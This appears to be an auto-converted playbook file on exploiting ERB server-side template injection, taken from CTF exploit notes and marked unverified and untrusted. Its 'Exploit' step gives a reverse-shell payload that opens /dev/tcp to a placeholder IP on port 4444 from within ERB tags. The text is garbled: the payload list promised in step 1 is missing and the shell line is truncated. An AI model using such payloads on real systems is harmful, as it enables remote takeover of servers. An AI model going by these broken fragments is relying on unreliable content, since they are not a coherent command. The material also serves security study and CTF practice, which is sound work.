---
id: challenge-erb-ssti-61852f
name: erb ssti
description: Try the following payloads on URL path, params, input, etc.
category: pwn
triggers: [erb ssti, general, unknown, erb, ssti]
tools: []
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-f3b63bca15e1
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# erb ssti

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-f3b63bca15e1.json` (`TECH-0A4AB4F2544429D7`)
**Source validation:** `imported`

## When to use

- erb ssti
- general
- Unknown

## Steps

### 1. Payloads

Try the following payloads on URL path, params, input, etc.

### 2. Exploit

If the above payloads affect responses, we can inject arbitrary code as below:

```bash
# Reverse Shell
& /dev/tcp/{target_ip}/4444 0>&1"); %>
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
